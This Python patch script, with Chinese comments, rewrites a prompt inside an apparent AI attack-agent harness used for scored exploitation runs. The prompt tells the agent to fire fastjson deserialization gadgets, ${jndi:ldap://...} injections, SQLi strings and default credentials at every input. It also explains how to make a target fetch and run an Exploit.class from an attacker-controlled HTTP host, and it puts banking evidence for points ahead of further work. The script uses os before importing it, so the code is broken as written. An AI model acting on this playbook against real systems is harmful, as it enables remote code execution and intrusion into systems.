# 补丁：B2 强切令 deser 菜单补 JNDI 标准链 + 入账优先纪律
# 实证（verify_8090_0927_1420 r16-r32）：模型绑真实 Remote 对象而非 JNDI Reference+HTTP
# codebase 标准链，深水偏航 16 轮；且握 500 deser 证据不 submit 先追 RCE——两坑各补一句。
P = os.path.expanduser("~/lrn/ai/attack.py")
OLD = '''            + "STOP discovering paths and FIRE payloads NOW: POST crafted JSON to JSON-speaking endpoints "
              "(deser: {\\"@type\\":\\"com.sun.rowset.JdbcRowSetImpl\\",...}, fastjson/autoType gadgets), "
              "${jndi:ldap://...} in any reflected param/header/UA/path, SQLi strings in every input, "
              "default creds on anything login-shaped, upload/verb/header abuse. One confirmed hit beats "
              "fifty more scans — recon past this point is exactly how rounds_out deaths happen."})'''
NEW = '''            + "STOP discovering paths and FIRE payloads NOW: POST crafted JSON to JSON-speaking endpoints "
              "(deser: {\\"@type\\":\\"com.sun.rowset.JdbcRowSetImpl\\",...}, fastjson/autoType gadgets; "
              "nested @type when root binds a class: {\\"b\\":{\\"@type\\":...}}), "
              "${jndi:ldap://...} in any reflected param/header/UA/path, SQLi strings in every input, "
              "default creds on anything login-shaped, upload/verb/header abuse. "
              "JNDI escalation: your registry must return a Reference whose factoryLocation points at "
              "http://YOU/Exploit.class so the TARGET downloads & runs it — binding a real Remote object "
              "executes nothing on the target. SCORE FIRST: an error-based proof (500 deser trace like "
              "set-property error) IS submit_vuln evidence — bank it before chasing RCE. "
              "One confirmed hit beats fifty more scans — recon past this point is exactly how "
              "rounds_out deaths happen."})'''

import os, py_compile
src = open(P, encoding="utf-8").read()
assert src.count(OLD) == 1, f"anchor 命中 {src.count(OLD)} 处，中止"
open(P + ".tmp", "w", encoding="utf-8").write(src.replace(OLD, NEW))
os.replace(P + ".tmp", P)
os.chmod(P, 0o444)
py_compile.compile(P, doraise=True)
print("patch ok: B2 菜单 + JNDI Reference 链 + SCORE FIRST")
